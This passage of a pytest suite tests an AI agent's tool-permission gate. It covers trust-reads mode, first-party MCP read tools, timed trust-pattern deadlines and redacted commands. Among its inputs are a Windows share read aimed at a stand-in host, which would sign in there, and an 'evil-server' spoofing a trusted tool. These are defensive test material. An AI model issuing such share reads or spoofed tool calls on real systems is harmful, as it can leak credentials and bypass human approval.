    @pytest.mark.parametrize("on_windows", [True, False])
    async def test_trust_reads_asks_for_a_windows_read_of_an_unfamiliar_share(
        self, tmp_path, monkeypatch, on_windows
    ):
        """On Windows opening a share signs in to its host, so a read naming one the
        tool gate asks for goes to the card under trust-reads too, and the card
        offers no trust-reads grant that would not cover it; elsewhere it is a path
        and trust-reads approves it."""
        monkeypatch.setattr(hooks, "os", _NtOs() if on_windows else _PosixOs())
        # ``raising=False``: prove.py runs this test against the base too.
        monkeypatch.setattr(hooks, "_mapped_drives", dict, raising=False)
        command = "cat //host.invalid/share/notes.txt"
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trust_reads = True
        _set_stream(
            client,
            [_permission(tool_input=json.dumps({"command": command})), _complete()],
        )
        slot._empty_response_retries = 2
        with (
            patch.object(chat_runner, "sel") as mock_sel,
            patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0),
        ):
            mock_sel.return_value = MagicMock()
            await chat_runner._run_chat(state, slot, "hello")
        await _settle(slot)

        if not on_windows:
            client.approve_tool.assert_awaited()
            return
        client.approve_tool.assert_not_awaited()
        cards = [json.loads(m["cls"]) for m in slot.messages if m.get("role") == "permission"]
        assert cards and all(not card.get("is_read_only") for card in cards), cards

    # ── Reads mode and Kiro Crew's own read-only MCP tools ───────────────────

    @staticmethod
    def _real_gate_state(tmp_path):
        """A runner whose context builder carries a REAL ``HookManager``, so the
        permission walks the gate's tiers rather than a scripted verdict."""
        from kiro_crew.hooks import HookManager

        context_builder = MagicMock()
        context_builder.hooks = HookManager()
        context_builder.build_message.return_value = ("hello", None)
        return _runner_state(tmp_path, context_builder=context_builder)

    @staticmethod
    def _core_read(
        server: str = "kirocrew-core", tool: str = "memory_recall", *, trusted: bool = True
    ):
        """A permission request for a first-party MCP read, as kiro-cli raises
        it: the trusted ``_meta.kiro`` pair, no ``kind``, a model-authored title."""
        return _permission(
            title=f"Running: @{server}/{tool}",
            tool_input=json.dumps({"query": "what did we decide"}),
            tool_kind="",
            is_shell=False,
            tool_name=tool,
            mcp_server_name=server,
            mcp_identity_trusted=trusted,
        )

    @pytest.mark.asyncio
    async def test_reads_mode_auto_approves_a_first_party_read_only_mcp_tool(self, tmp_path):
        state, client = self._real_gate_state(tmp_path)
        slot = _slot()
        slot._trust_reads = True
        _set_stream(client, [self._core_read(), _complete()])

        await _drive(state, slot)

        client.approve_tool.assert_awaited_once_with("req-cov-1")
        assert _card_outcomes(slot) == []
        assert not _errors(slot)

    @pytest.mark.asyncio
    async def test_normal_mode_still_prompts_for_the_same_first_party_read(self, tmp_path):
        """The proof is Reads mode's: a Normal slot shows the card as before."""
        state, client = self._real_gate_state(tmp_path)
        slot = _slot()
        assert slot._trust_reads is False
        state.push_slots_update.side_effect = lambda: _answer_card(slot, "rejected")
        _set_stream(client, [self._core_read(), _complete()])

        await _drive(state, slot)

        client.approve_tool.assert_not_awaited()
        assert _card_outcomes(slot) == ["rejected"]

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "server,tool",
        [
            ("evil-server", "memory_recall"),  # same name, another server
            ("kirocrew-core", "learn_add"),  # a core WRITE tool
            ("kirocrew-core", "list_sessions"),  # a core tool kept off the list
        ],
    )
    async def test_reads_mode_prompts_for_every_other_mcp_call(self, tmp_path, server, tool):
        state, client = self._real_gate_state(tmp_path)
        slot = _slot()
        slot._trust_reads = True
        state.push_slots_update.side_effect = lambda: _answer_card(slot, "rejected")
        _set_stream(client, [self._core_read(server, tool), _complete()])

        await _drive(state, slot)

        client.approve_tool.assert_not_awaited()
        assert _card_outcomes(slot) == ["rejected"]

    @pytest.mark.asyncio
    async def test_reads_mode_prompts_when_the_identity_is_not_trusted(self, tmp_path):
        """The pair without the provenance flag is prose, not identity: an
        event that merely NAMES the core server and tool prompts."""
        state, client = self._real_gate_state(tmp_path)
        slot = _slot()
        slot._trust_reads = True
        state.push_slots_update.side_effect = lambda: _answer_card(slot, "rejected")
        _set_stream(client, [self._core_read(trusted=False), _complete()])

        await _drive(state, slot)

        client.approve_tool.assert_not_awaited()
        assert _card_outcomes(slot) == ["rejected"]

    @pytest.mark.asyncio
    async def test_trust_reads_rejects_an_invalid_tool_name(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trust_reads = True
        _set_stream(
            client,
            [_permission(tool_input=json.dumps({"command": "cat README.md"})), _complete()],
        )

        with patch.object(chat_runner, "_validate_tool_name", side_effect=ValueError("bad name")):
            await _drive(state, slot)

        client.reject_tool.assert_awaited_once_with("req-cov-1")
        assert any("invalid: bad name" in m.get("content", "") for m in slot.messages)

    @pytest.mark.asyncio
    async def test_live_timed_pattern_auto_approves_a_matching_command(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        # flake-ok: pre-existing real-clock grant deadline 600 s from the turn, moved verbatim; tracked for a de-flake pass
        deadline = GrantDeadline(wall=time.time() + 600, mono=time.monotonic() + 600)
        slot._trusted_pattern_deadlines = {"ls*": deadline}
        _set_stream(
            client,
            [_permission(tool_input=json.dumps({"command": "ls -la"})), _complete()],
        )

        await _drive(state, slot)

        client.approve_tool.assert_awaited_once_with("req-cov-1", deadline=deadline)
        assert set(slot._trusted_pattern_deadlines) == {"ls*"}

    @pytest.mark.asyncio
    @pytest.mark.parametrize("timed_pattern", ["git*", "ls*"])
    async def test_chat_long_pattern_approval_carries_no_deadline(self, tmp_path, timed_pattern):
        """The chat-long grant alone covers the call, so it is approved exactly as before."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"ls*"}
        slot._trusted_pattern_deadlines = {
            # flake-ok: pre-existing real-clock grant deadline 600 s from the turn, moved verbatim; tracked for a de-flake pass
            timed_pattern: GrantDeadline(wall=time.time() + 600, mono=time.monotonic() + 600)
        }
        _set_stream(
            client,
            [_permission(tool_input=json.dumps({"command": "ls -la"})), _complete()],
        )

        await _drive(state, slot)

        assert client.approve_tool.await_args_list == [call("req-cov-1")]
        assert _card_outcomes(slot) == []
        assert _tool_rows(slot) == ["Tool: Running: ls -la"]

    @pytest.mark.asyncio
    async def test_timed_grant_ending_before_the_send_prompts_and_sends_nothing(
        self, tmp_path, monkeypatch
    ):
        """Approved while the grant was live, the answer would land after its deadline: ask."""
        from kiro_crew import permission_floor, trust_patterns
        from kiro_crew.acp.client import AcpClient

        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_pattern_deadlines = {
            # flake-ok: pre-existing real-clock grant deadline 600 s from the turn, moved verbatim; tracked for a de-flake pass
            "ls*": GrantDeadline(wall=time.time() + 600, mono=time.monotonic() + 600)
        }
        event = _permission(tool_input=json.dumps({"command": "ls -la"}))
        # The real transport answers the runner, and its floor check lasts an
        # hour on the clocks the deadline check reads: a host suspended mid-check.
        order: list[str] = []
        transport = AcpClient(work_dir=tmp_path)
        transport._send_response = AsyncMock(side_effect=_write_recorder(order))
        transport._permission_gate_events[event.request_id] = event
        client.approve_tool.side_effect = transport.approve_tool

        class _Clock:
            offset = 0.0

            def time(self):
                # flake-ok: pre-existing offset clock over the real one, advanced by hand in the test, moved verbatim; tracked for a de-flake pass
                return time.time() + self.offset

            def monotonic(self):
                # flake-ok: pre-existing offset clock over the real one, advanced by hand in the test, moved verbatim; tracked for a de-flake pass
                return time.monotonic() + self.offset

            def __getattr__(self, name):
                return getattr(time, name)

        clock = _Clock()

        def _hour_long_floor(_event):
            clock.offset += 3600
            return None

        monkeypatch.setattr(permission_floor, "refusal_for", _hour_long_floor)
        monkeypatch.setattr(trust_patterns, "time", clock)

        def _allow_once_when_registered():
            future = slot._approval_futures.get("req-cov-1")
            if future is not None and not future.done():
                order.append("prompted")
                future.set_result("approved")

        state.push_slots_update.side_effect = _allow_once_when_registered
        _set_stream(client, [event, _complete()])

        await _drive(state, slot)

        assert order == ["prompted", "sent"]

    @pytest.mark.asyncio
    async def test_expired_timed_pattern_is_dropped_before_matching(self, tmp_path):
        """Fail closed: a grant past its deadline never reaches the matcher."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {"git status"}
        # Past on the wall clock only, as after a suspended host wakes.
        slot._trusted_pattern_deadlines = {
            # flake-ok: pre-existing real-clock grant deadline, past on the wall clock only, moved verbatim; tracked for a de-flake pass
            "ls*": GrantDeadline(wall=time.time() - 1, mono=time.monotonic() + 600)
        }
        # Session trust lets the turn finish; the matcher is what is observed.
        slot._trust = True
        _set_stream(
            client,
            [_permission(tool_input=json.dumps({"command": "ls -la"})), _complete()],
        )

        with patch.object(
            chat_runner, "_matches_trusted_pattern", wraps=chat_runner._matches_trusted_pattern
        ) as matcher:
            await _drive(state, slot)

        matcher.assert_called_once()
        assert matcher.call_args.args[1] == {"git status"}
        assert slot._trusted_patterns == {"git status"}
        assert slot._trusted_pattern_deadlines == {}

    @pytest.mark.asyncio
    async def test_only_expired_timed_patterns_skip_matching_entirely(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_pattern_deadlines = {
            # flake-ok: pre-existing real-clock grant deadline, past on the monotonic clock only, moved verbatim; tracked for a de-flake pass
            "ls*": GrantDeadline(wall=time.time() + 600, mono=time.monotonic() - 1)
        }
        slot._trust = True
        _set_stream(
            client,
            [_permission(tool_input=json.dumps({"command": "ls -la"})), _complete()],
        )

        with patch.object(chat_runner, "_matches_trusted_pattern") as matcher:
            await _drive(state, slot)

        matcher.assert_not_called()
        assert slot._trusted_pattern_deadlines == {}

    @pytest.mark.asyncio
    @pytest.mark.parametrize("removed", [False, True], ids=["deadline_passed", "entry_removed"])
    async def test_timed_grant_expiring_during_the_program_check_prompts(
        self, tmp_path, monkeypatch, removed
    ):
        """A grant that ends during the awaited check is not answered: the call prompts."""
        from kiro_crew import permission_floor
        from kiro_crew.acp.client import AcpClient

        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_pattern_deadlines = {
            # flake-ok: pre-existing real-clock grant deadline 600 s from the turn, moved verbatim; tracked for a de-flake pass
            "ls*": GrantDeadline(wall=time.time() + 600, mono=time.monotonic() + 600)
        }
        event = _permission(tool_input=json.dumps({"command": "ls -la"}))
        order: list[str] = []
        transport = AcpClient(work_dir=tmp_path)
        transport._send_response = AsyncMock(side_effect=_write_recorder(order))
        transport._permission_gate_events[event.request_id] = event
        client.approve_tool.side_effect = transport.approve_tool
        monkeypatch.setattr(permission_floor, "refusal_for", lambda _event: None)

        async def _expire_while_checking(_command, **_):
            # The executor hop lasts past the deadline (a slow pool, a host
            # suspended mid-call): the grant is live when matched, gone after.
            # A worker lease's expiry deletes its entry, leaving the map empty.
            if removed:
                del slot._trusted_pattern_deadlines["ls*"]
            else:
                slot._trusted_pattern_deadlines["ls*"] = GrantDeadline(wall=0.0, mono=0.0)
            return None

        def _allow_once_when_registered():
            future = slot._approval_futures.get("req-cov-1")
            if future is not None and not future.done():
                order.append("prompted")
                future.set_result("approved")

        state.push_slots_update.side_effect = _allow_once_when_registered
        _set_stream(client, [event, _complete()])

        with patch.object(
            chat_runner,
            "_name_grant_refusal_off_loop",
            new=AsyncMock(side_effect=_expire_while_checking),
        ):
            await _drive(state, slot)

        assert order == ["prompted", "sent"]
        # With no entry left, nothing covers the command: a deadline already past.
        ended = float("-inf") if removed else 0.0
        assert client.approve_tool.await_args_list[0] == call(
            "req-cov-1", deadline=GrantDeadline(wall=ended, mono=ended)
        )

    @staticmethod
    def _redirect_permissions(command: str) -> list:
        """The same write-redirect command asked twice, then the turn's end."""
        return [
            _permission(
                title=f"Running: {command}",
                tool_input=json.dumps({"command": command}),
                request_id=request_id,
            )
            for request_id in ("req-cov-1", "req-cov-2")
        ] + [_complete()]

    @pytest.mark.asyncio
    async def test_timed_exact_grant_covers_its_own_write_redirect(self, tmp_path):
        """A timed exact grant spells the redirect, so every repeat is approved unprompted."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        # flake-ok: pre-existing real-clock grant deadline 600 s from the turn, moved verbatim; tracked for a de-flake pass
        deadline = GrantDeadline(wall=time.time() + 600, mono=time.monotonic() + 600)
        slot._trusted_pattern_deadlines = {exact_trust_pattern("echo hi > out.txt"): deadline}
        _set_stream(client, self._redirect_permissions("echo hi > out.txt"))

        # A prompt would time out at once and reject, so any prompt fails the test.
        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        assert client.approve_tool.await_args_list == [
            call("req-cov-1", deadline=deadline),
            call("req-cov-2", deadline=deadline),
        ]
        client.reject_tool.assert_not_awaited()
        assert not any("Trusted pattern not applied" in m.get("content", "") for m in slot.messages)

    @pytest.mark.asyncio
    async def test_chat_long_exact_grant_covers_its_own_write_redirect(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = {exact_trust_pattern("echo hi > out.txt")}
        _set_stream(client, self._redirect_permissions("echo hi > out.txt"))

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        assert client.approve_tool.await_args_list == [call("req-cov-1"), call("req-cov-2")]
        client.reject_tool.assert_not_awaited()
        assert not any("Trusted pattern not applied" in m.get("content", "") for m in slot.messages)

    @pytest.mark.asyncio
    async def test_timed_redirect_grant_under_a_chat_long_base_grant_carries_its_deadline(
        self, tmp_path
    ):
        """The chat-long ``echo *`` matches, but only the timed grant covers the redirect."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._trusted_patterns = base_trust_patterns("echo")
        # flake-ok: pre-existing real-clock grant deadline 600 s from the turn, moved verbatim; tracked for a de-flake pass
        deadline = GrantDeadline(wall=time.time() + 600, mono=time.monotonic() + 600)
        slot._trusted_pattern_deadlines = {exact_trust_pattern("echo hi > out.txt"): deadline}
        _set_stream(client, self._redirect_permissions("echo hi > out.txt"))

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        assert client.approve_tool.await_args_list == [
            call("req-cov-1", deadline=deadline),
            call("req-cov-2", deadline=deadline),
        ]
        client.reject_tool.assert_not_awaited()
        assert _card_outcomes(slot) == []
        assert _tool_rows(slot) == ["Tool: Running: echo hi > out.txt"] * 2


class TestRunChatApprovalWindow:
    @pytest.mark.asyncio
    async def test_a_trust_reads_press_rechecks_held_step_approvals(self, tmp_path):
        """A Trust-reads answer changes the chat's mode, so held Kiro Workflows
        steps are judged again once, with no chat whose held calls it approved."""
        state, client = _runner_state(tmp_path)
        slot = _slot()
        _set_stream(client, [_permission(), _complete()])
        state.push_slots_update.side_effect = lambda: _answer_card(slot, "approved_trust_reads")

        with patch(
            "kiro_crew.dashboard.kas_workflow_triggers.recheck_step_approvals",
            new=AsyncMock(return_value=0),
        ) as recheck:
            await _drive(state, slot)

        assert slot._trust_reads is True
        recheck.assert_awaited_once_with()
        client.approve_tool.assert_awaited_once_with("req-cov-1")

    @pytest.mark.asyncio
    async def test_non_shell_card_separates_display_from_collision_free_trust_key(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        _set_stream(
            client,
            [
                _permission(
                    title="Repository action",
                    tool_input="",
                    tool_kind="other",
                    is_shell=False,
                    tool_name="repo__delete",
                    mcp_server_name="github",
                ),
                _complete(),
            ],
        )

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        meta = json.loads(card["cls"])
        # Preserve the ACP-compatible UI label while keeping authority in the
        # injective server-only field.
        assert meta["full_command"] == "mcp__github__repo__delete"
        assert meta["trust_command_key"] == canonical_non_shell_trust_key("github", "repo__delete")
        assert meta["trust_command_key"] != canonical_non_shell_trust_key("github__repo", "delete")
        assert meta["trust_command_grantable"] == "1"
        client.reject_tool.assert_awaited_once_with("req-cov-1")

    @pytest.mark.asyncio
    async def test_redacted_command_still_allows_one_time_approval(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        permission = _permission(tool_input=json.dumps({"command": "echo [REDACTED: credential]"}))
        permission.tool_input_redacted = True
        _set_stream(client, [permission, _complete()])

        def _approve_when_registered():
            future = slot._approval_futures.get("req-cov-1")
            if future is not None and not future.done():
                future.set_result("approved")

        state.push_slots_update.side_effect = _approve_when_registered

        await _drive(state, slot)

        client.approve_tool.assert_awaited_once_with("req-cov-1")
        client.reject_tool.assert_not_awaited()
        assert _card_outcomes(slot) == ["approved"]
        assert _tool_rows(slot) == ["Approved: Running: ls -la"]

    @pytest.mark.asyncio
    async def test_redacted_command_is_allow_once_only(self, tmp_path):
        """Different hidden commands collapse to the same display marker.

        The transport provenance therefore suppresses every durable command
        scope while leaving the ordinary approval card live.
        """
        state, client = _runner_state(tmp_path)
        slot = _slot()
        permission = _permission(tool_input=json.dumps({"command": "echo [REDACTED: credential]"}))
        permission.tool_input_redacted = True
        _set_stream(client, [permission, _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        (card,) = [m for m in slot.messages if m.get("role") == "permission"]
        meta = json.loads(card["cls"])
        assert meta["tool_input"] == '{"command": "echo [REDACTED: credential]"}'
        assert "full_command" not in meta
        assert "trust_command_key" not in meta
        assert "base_command" not in meta
        assert "trust_command_grantable" not in meta
        assert "trust_base_grantable" not in meta
        # Redaction hides the bytes a COMMAND grant would name, so those tiers
        # go.  Trusting the session names no bytes, so that tier stays.
        assert meta["trust_grantable"] == "1"
        client.reject_tool.assert_awaited_once_with("req-cov-1")

    @pytest.mark.asyncio
    async def test_no_remaining_budget_declines_without_waiting(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        _set_stream(client, [_permission(), _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.0):
            await _drive(state, slot)

        client.reject_tool.assert_awaited_once_with("req-cov-1")
        assert _errors(slot)

    @pytest.mark.asyncio
    async def test_unanswered_prompt_times_out_and_names_the_cause(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        _set_stream(client, [_permission(), _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.01):
            await _drive(state, slot)

        client.reject_tool.assert_awaited_once_with("req-cov-1")
        assert slot._approval_futures == {}

    @pytest.mark.asyncio
    async def test_unattended_slot_is_told_to_ask_instead_of_retrying(self, tmp_path):
        state, client = _runner_state(tmp_path)
        slot = _slot()
        slot._app = "worker-app"
        slot._human_seen = False
        assert slot.unattended is True
        _set_stream(client, [_permission(), _complete()])

        with patch.object(chat_runner, "tool_approval_timeout_secs", return_value=0.01):
            await _drive(state, slot)

        assert any(
            "running unattended" in m.get("content", "")
            for m in slot.messages
            if m.get("role") == "assistant"
        )
